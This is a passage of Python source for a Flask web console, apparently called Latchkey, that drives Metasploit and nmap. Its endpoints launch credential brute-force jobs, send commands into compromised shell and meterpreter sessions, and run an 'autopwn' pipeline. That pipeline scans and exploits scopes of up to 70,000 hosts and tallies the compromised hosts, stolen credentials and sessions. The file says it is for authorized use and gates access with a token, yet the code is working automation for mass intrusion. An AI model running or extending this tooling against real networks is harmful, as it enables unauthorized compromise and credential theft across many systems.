    user_file = (body.get("user_file") or "").strip()
    pass_file = (body.get("pass_file") or "").strip()
    job = APP.new_job("brute", f"brute {module} @ {ip}:{port}")
    t = threading.Thread(target=_brute_worker,
                         args=(job, ip, port, service, module, user_file,
                               pass_file), daemon=True)
    t.start()
    return jsonify({"ok": True, "job": job.dict()})


def _brute_worker(job, ip, port, service, module, user_file, pass_file):
    try:
        if not (user_file and pass_file):
            u, p = APP.resolve_wordlists()
            user_file = user_file or u
            pass_file = pass_file or p
        if not APP.run.has_host(ip):
            APP.run.add_host(ip)
        _maybe_attacking(ip)
        creds, sessions = APP.msf.brute_service(service, module, ip, port,
                                                user_file, pass_file)
        for c in creds:
            APP.run.add_credential(ip, c)
        for s in sessions:
            APP.run.add_session(ip, s)
        if creds or sessions:
            _finalize_host(ip)
        APP.finish_job(job, "done",
                       f"{len(creds)} credential(s), {len(sessions)} session(s)")
    except Exception as e:
        logger.exception("brute worker failed")
        APP.finish_job(job, "error", str(e))
    finally:
        APP.tick()


# -- sessions ---------------------------------------------------------------

@app.route("/api/sessions")
@require_token
def api_sessions():
    if not _engine_ready():
        return jsonify({"sessions": []})
    try:
        raw = APP.msf.session_list()
    except Exception as e:
        return jsonify({"error": str(e)}), 500
    out = []
    for sid, meta in raw.items():
        peer = str(meta.get("tunnel_peer") or "")
        ip = (meta.get("session_host") or meta.get("target_host")
              or (peer.rsplit(":", 1)[0] if ":" in peer else peer))
        out.append({
            "session_id": str(sid),
            "type": str(meta.get("type", "")),
            "ip": str(ip or ""),
            "module": meta.get("via_exploit") or "",
            "payload": (meta.get("via_payload") or "").replace("payload/", ""),
            "info": str(meta.get("info", "")),
        })
    out.sort(key=lambda s: _int_or(s["session_id"]))
    return jsonify({"sessions": out})


@app.route("/api/session/<sid>/read", methods=["POST"])
@require_token
def api_session_read(sid):
    if not _engine_ready():
        return jsonify({"error": "engine not connected"}), 409
    with APP.session_lock(sid):
        handle, stype = APP.msf.session_handle(sid)
        if handle is None:
            return jsonify({"error": f"session {sid} not attachable "
                                     f"(type {stype or 'unknown'})",
                            "type": stype}), 400
        try:
            if stype == "meterpreter":
                out = ""
            else:
                from msf import _shell_read
                out = _shell_read(handle)
        except Exception as e:
            return jsonify({"error": str(e)}), 500
    return jsonify({"type": stype, "data": out})


@app.route("/api/session/<sid>/write", methods=["POST"])
@require_token
def api_session_write(sid):
    if not _engine_ready():
        return jsonify({"error": "engine not connected"}), 409
    body = request.get_json(force=True, silent=True) or {}
    cmd = body.get("cmd", "")
    with APP.session_lock(sid):
        handle, stype = APP.msf.session_handle(sid)
        if handle is None:
            return jsonify({"error": f"session {sid} not attachable "
                                     f"(type {stype or 'unknown'})"}), 400
        try:
            if stype == "meterpreter":
                out = handle.run_with_output(cmd + "\n", ["\n"])
            else:
                from msf import _shell_read
                handle.write(cmd + "\n")
                time.sleep(0.4)
                out = _shell_read(handle)
        except Exception as e:
            return jsonify({"error": str(e)}), 500
    return jsonify({"type": stype, "data": out})


@app.route("/api/session/<sid>/stop", methods=["POST"])
@require_token
def api_session_stop(sid):
    if not _engine_ready():
        return jsonify({"error": "engine not connected"}), 409
    try:
        ok = APP.msf.session_stop(sid)
    except Exception as e:
        return jsonify({"error": str(e)}), 500
    APP.tick()
    return jsonify({"ok": ok})


# -- autopwn ----------------------------------------------------------------

@app.route("/api/autopwn/start", methods=["POST"])
@require_token
def api_autopwn_start():
    if not _engine_ready():
        return jsonify({"error": "engine not connected"}), 409
    with APP.lock:
        if APP.autopwn_thread is not None and APP.autopwn_thread.is_alive():
            return jsonify({"error": "an autopwn run is already in progress"}), 409
    body = request.get_json(force=True, silent=True) or {}
    scope = (body.get("scope") or "").strip()
    if not scope:
        return jsonify({"error": "scope required"}), 400
    try:
        targets = _expand_scope(scope)
    except Exception as e:
        return jsonify({"error": f"bad scope: {e}"}), 400
    if not targets:
        return jsonify({"error": "scope expanded to no targets"}), 400
    opts = {
        "stop_at_first_session": bool(body.get("stop_at_first_session", False)),
        "min_rank": (body.get("min_rank") or "good"),
        "full_ports": bool(body.get("full_ports", True)),
        "mincvss": float(body.get("mincvss", 7.0)),
    }
    job = APP.new_job("autopwn", f"autopwn {scope} ({len(targets)} host(s))")
    t = threading.Thread(target=_autopwn_worker, args=(job, targets, opts),
                         daemon=True)
    with APP.lock:
        APP.autopwn_thread = t
    t.start()
    return jsonify({"ok": True, "job": job.dict(), "targets": len(targets)})


def _autopwn_worker(job, targets, opts):
    """Drive the real Orchestrator against a dedicated RunState that becomes the
    console's active model. Uses its own MsfClient/Scanner/MsfdManager so its
    teardown (which logs the client out and may stop msfrpcd) never touches the
    console's engine; msfd autostart is off so it attaches to the daemon the
    console already started and never kills it. The shared FirewallManager is
    reused so disable/restore is coordinated with the console."""
    os.environ.setdefault(_REEXEC_SENTINEL, "1")
    from orchestrator import Orchestrator, OrchestratorConfig
    prev_run = APP.run
    run = RunState(mode="autopwn", checkpoint_path="vapt_run_checkpoint.json",
                   findings_path="vapt_findings.json")
    run.add_hosts(targets)
    APP.run = run                      # the UI now renders the autopwn run
    APP.tick()

    scfg = ScanConfig(nmap_path=APP.scfg.nmap_path,
                      full_ports=opts["full_ports"], mincvss=opts["mincvss"])
    scanner = Scanner(scfg, on_activity=APP.on_activity)
    mcfg = MsfConfig.from_env(host=APP.mcfg.host, port=APP.mcfg.port,
                              password=APP.mcfg.password, ssl=APP.mcfg.ssl,
                              rank_floor=RANK_VALUES.get(opts["min_rank"], 400))
    client = MsfClient(mcfg, on_activity=APP.on_activity)
    msfd = MsfdManager(host=mcfg.host, port=mcfg.port, password=mcfg.password,
                       ssl=mcfg.ssl, username=mcfg.username, autostart=False)
    try:
        client.connect()
    except MsfUnavailable as e:
        APP.finish_job(job, "error", f"msfrpcd connect failed: {e}")
        APP.run = prev_run
        return
    ocfg = OrchestratorConfig(
        stop_at_first_session=opts["stop_at_first_session"],
        keep_msfrpcd=True)             # never let teardown stop the shared daemon
    orch = Orchestrator(run, scanner, client, APP.fw, msfd, ocfg)
    with APP.lock:
        APP.autopwn_orch = orch
    try:
        orch.run_pipeline(display=None)
        s = run.stats()
        APP.finish_job(job, "done",
                       f"{s.compromised} compromised, {s.sessions} session(s), "
                       f"{s.credentials} cred(s), {s.access} access")
    except Exception as e:
        logger.exception("autopwn run failed")
        APP.finish_job(job, "error", str(e))
    finally:
        try:
            client.close()
        except Exception:
            pass
        with APP.lock:
            APP.autopwn_orch = None
        APP.tick()


@app.route("/api/autopwn/stop", methods=["POST"])
@require_token
def api_autopwn_stop():
    with APP.lock:
        orch = APP.autopwn_orch
    if orch is None:
        return jsonify({"ok": False, "message": "no autopwn run in progress"})
    try:
        orch._stop.set()
        APP.on_activity("phase", "autopwn stop requested; draining safely")
    except Exception as e:
        return jsonify({"ok": False, "message": str(e)}), 500
    return jsonify({"ok": True, "message": "stop requested; teardown will "
                                           "restore the firewall and flush findings"})


# ===========================================================================
# Small helpers used by the routes.
# ===========================================================================

def _engine_ready():
    return APP is not None and APP.connected and APP.msf is not None


def _maybe_attacking(ip):
    try:
        st = APP.run.get_state(ip)
        if st == HostState.ANALYZED:
            APP.run.transition(ip, HostState.ATTACKING)
    except Exception:
        pass


def _finalize_host(ip):
    try:
        host = APP.run.host_copy(ip)
        if host and host.is_compromised and host.state not in TERMINAL_STATES:
            if host.state == HostState.ANALYZED:
                APP.run.transition(ip, HostState.ATTACKING)
            APP.run.transition(ip, HostState.COMPROMISED)
    except Exception:
        pass


def _expand_scope(scope):
    """Reuse the orchestrator's scope expansion (IPs, CIDRs, a-b ranges,
    hostnames), so the console accepts exactly what the CLI does."""
    os.environ.setdefault(_REEXEC_SENTINEL, "1")
    from orchestrator import expand_targets
    specs = [s for s in scope.replace(",", " ").split() if s]
    return expand_targets(specs, max_hosts=70000)


def _rank_num(rank):
    if isinstance(rank, (int, float)):
        return int(rank)
    return RANK_VALUES.get(str(rank).strip().lower(), 0)


def _entry_cves(entry):
    refs = entry.get("references") or entry.get("refs") or []
    out = []
    for r in refs:
        try:
            if str(r[0]).upper() == "CVE":
                out.append("CVE-" + str(r[1]))
        except Exception:
            continue
    return out


def _info_refs(info):
    if not isinstance(info, dict):
        return []
    out = []
    for r in info.get("references") or []:
        try:
            out.append(f"{r[0]}-{r[1]}")
        except Exception:
            continue
    return out[:30]


def _int_or(s, default=0):
    try:
        return int(s)
    except (TypeError, ValueError):
        return default


def _ip_sort_key(ip):
    try:
        import ipaddress
        return (0, int(ipaddress.ip_address(ip)))
    except ValueError:
        return (1, ip)


# ===========================================================================
# Entry point.
# ===========================================================================

def _parse_args(argv):
    p = argparse.ArgumentParser(
        prog="latchkey-webgui",
        description="Browser control console for the Latchkey engine "
                    "(authorized use only)")
    p.add_argument("--host", default="127.0.0.1",
                   help="address to bind the web console (default 127.0.0.1; "
                        "use an SSH port-forward to reach it remotely)")
    p.add_argument("--port", type=int, default=8777,
                   help="web console port (default 8777)")
    p.add_argument("--token", default="",
                   help="bearer token for the console; a random one is generated "
                        "when omitted (required unless --no-token)")
    p.add_argument("--no-token", action="store_true",
                   help="disable the token gate (only safe on a loopback bind)")
    # msfrpcd wiring (mirrors the orchestrator flags)
    p.add_argument("--msf-host", default="127.0.0.1")
    p.add_argument("--msf-port", type=int, default=55553)
    p.add_argument("--msf-pass", default=None, help="else MSF_RPC_PASS / config")
    p.add_argument("--msf-user", default="msf")
    ssl = p.add_mutually_exclusive_group()
    ssl.add_argument("--msf-ssl", dest="msf_ssl", action="store_true", default=True)
    ssl.add_argument("--no-msf-ssl", dest="msf_ssl", action="store_false")
    p.add_argument("--msfrpcd-path", default="msfrpcd")
    p.add_argument("--no-msf-autostart", action="store_true",
                   help="attach to an already-running msfrpcd")
    p.add_argument("--nmap-path", default="nmap")
    p.add_argument("--connect-on-start", action="store_true",
                   help="connect to msfrpcd (and autostart it) at launch rather "
                        "than when the console's Connect button is pressed")
    p.add_argument("--venv-dir", default=DEFAULT_VENV_DIR)
    p.add_argument("--no-venv", action="store_true")
    p.add_argument("-v", "--verbose", action="store_true")
    return p.parse_args(argv)


def main(argv=None):
    global APP, _TOKEN
    args = _parse_args(argv or sys.argv[1:])
    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s %(levelname)s %(name)s: %(message)s")

    if hasattr(os, "geteuid") and os.geteuid() != 0:
        logger.warning("not running as root: nmap SYN scan, the firewall toggle, "
                       "and reverse listeners will fail. Re-run with sudo.")

    _TOKEN = "" if args.no_token else (args.token or secrets.token_urlsafe(16))

    mcfg = MsfConfig.from_env(host=args.msf_host, port=args.msf_port,
                              password=args.msf_pass, ssl=args.msf_ssl,
                              username=args.msf_user)
    scfg = ScanConfig(nmap_path=args.nmap_path)
    APP = AppState(mcfg, scfg, args)

    if args.connect_on_start:
        ok, msg = APP.connect_engine()
        logger.info("engine connect: %s", msg)

    # a light background ticker so the UI stays live even if an action forgets
    def _heartbeat():
        while True:
            time.sleep(2.0)
            try:
                APP.tick()
            except Exception:
                pass
    threading.Thread(target=_heartbeat, name="heartbeat", daemon=True).start()

    shown = args.host if args.host != "0.0.0.0" else "<this-host>"
    url = f"http://{shown}:{args.port}/"
    if _TOKEN:
        url += f"?token={_TOKEN}"
    banner = (f"\n  {TOOL} web console {VERSION}\n"
              f"  open: {url}\n")
    if args.host == "127.0.0.1":
        banner += ("  (loopback bind; from a laptop/tablet run:  "
                   f"ssh -L {args.port}:127.0.0.1:{args.port} user@thisbox )\n")
    elif not _TOKEN:
        banner += "  WARNING: bound off-loopback with no token gate.\n"
    print(banner, file=sys.stderr)

    app.run(host=args.host, port=args.port, threaded=True, debug=False,
            use_reloader=False)


if __name__ == "__main__":
    main()
